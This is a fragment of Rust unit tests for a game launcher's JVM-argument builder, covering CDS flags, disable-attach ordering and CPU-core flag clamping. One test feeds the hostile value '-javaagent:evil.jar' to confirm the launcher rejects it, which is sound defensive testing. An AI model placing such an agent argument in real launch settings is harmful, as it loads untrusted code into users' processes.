        let (_dir, archive) = cds_archive_fixture("cds_flags_attach");

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(authlib_agent()),
            true,
            Some(archive.as_path()),
            None,
        )
        .expect("аргументы собираются");

        assert_eq!(
            args.last().map(String::as_str),
            Some(DISABLE_ATTACH_FLAG),
            "disable-attach остаётся последним jvm-аргументом: {args:?}"
        );
    }

    #[test]
    fn forbidden_user_arg_still_aborts_with_cds_flags() {
        let (_dir, archive) = cds_archive_fixture("cds_flags_guard");

        let error = finalize_jvm_args(
            vec!["-Xmx4G".to_string(), "-javaagent:evil.jar".to_string()],
            None,
            false,
            Some(archive.as_path()),
            None,
        )
        .expect_err("запрещённый пользовательский аргумент отклоняется и с CDS-флагами");

        assert!(
            error.to_string().contains("-javaagent:evil.jar"),
            "ошибка должна называть аргумент пользователя: {error}"
        );
    }
}

#[cfg(test)]
mod cpu_cores_flag_tests {
    use super::{
        active_processor_count_flag, finalize_jvm_args, ACTIVE_PROCESSOR_COUNT_MIN_JAVA_MAJOR,
    };
    use crate::utils::env_info::available_cpu_cores;

    #[test]
    fn auto_cores_and_unknown_java_add_no_flag() {
        assert_eq!(active_processor_count_flag(None, Some(21)), None);
        assert_eq!(
            active_processor_count_flag(None, None),
            None,
            "«Авто» — флаг не ставится при любой версии Java"
        );
        assert_eq!(
            active_processor_count_flag(Some(4), None),
            None,
            "неизвестная мажорная версия Java — флаг не ставится"
        );
    }

    #[test]
    fn java_before_10_does_not_get_the_flag() {
        assert_eq!(
            active_processor_count_flag(Some(4), Some(8)),
            None,
            "Java 8 может быть старше 8u191 — флаг не ставится"
        );
        assert_eq!(active_processor_count_flag(Some(4), Some(9)), None);
        assert_eq!(
            active_processor_count_flag(Some(4), Some(ACTIVE_PROCESSOR_COUNT_MIN_JAVA_MAJOR)),
            Some("-XX:ActiveProcessorCount=4".to_string())
        );
    }

    #[test]
    fn zero_cores_falls_back_to_auto() {
        assert_eq!(
            active_processor_count_flag(Some(0), Some(21)),
            None,
            "некорректный 0 не превращается в -XX:ActiveProcessorCount=1"
        );
    }

    #[test]
    fn cores_above_available_are_clamped() {
        let available = available_cpu_cores().expect("число ядер хоста");
        let requested = available.saturating_add(1);

        let flag = active_processor_count_flag(Some(requested), Some(21))
            .expect("значение выше доступного клампится, а не отбрасывается");

        assert_eq!(flag, format!("-XX:ActiveProcessorCount={available}"));
    }

    #[test]
    fn cpu_flag_is_added_exactly_once_before_user_args() {
        let args = finalize_jvm_args(
            vec![
                "-Xmx4G".to_string(),
                "-XX:ActiveProcessorCount=2".to_string(),
            ],
            None,
            false,
            None,
            Some("-XX:ActiveProcessorCount=4".to_string()),
        )
        .expect("аргументы собираются");

        let count = args
            .iter()
            .filter(|arg| *arg == "-XX:ActiveProcessorCount=4")
            .count();
        assert_eq!(
            count, 1,
            "лаунчерский флаг добавляется ровно один раз: {args:?}"
        );
        let launcher_flag = args
            .iter()
            .position(|arg| arg == "-XX:ActiveProcessorCount=4")
            .expect("лаунчерский флаг добавлен");
        let user_flag = args
            .iter()
            .position(|arg| arg == "-XX:ActiveProcessorCount=2")
            .expect("пользовательский аргумент сохранён");
        assert!(
            launcher_flag < user_flag,
            "лаунчерский флаг стоит до пользовательского, последний побеждает в JVM: {args:?}"
        );
    }

    #[test]
    fn cpu_flag_stays_after_authlib_agent() {
        let agent = "-javaagent:/game/authlib-injector.jar=https://server.example".to_string();

        let args = finalize_jvm_args(
            vec!["-Xmx4G".to_string()],
            Some(agent.clone()),
            false,
            None,
            Some("-XX:ActiveProcessorCount=4".to_string()),
        )
        .expect("аргументы собираются");

        assert_eq!(args[0], agent, "агент остаётся первым jvm-аргументом");
        assert_eq!(args[1], "-XX:ActiveProcessorCount=4");
        assert_eq!(args[2], "-Xmx4G");
    }

    #[test]
    fn cpu_flag_absent_when_none() {
        let args = finalize_jvm_args(vec!["-Xmx4G".to_string()], None, false, None, None)
            .expect("аргументы собираются");

        assert_eq!(args, vec!["-Xmx4G".to_string()]);
    }
}
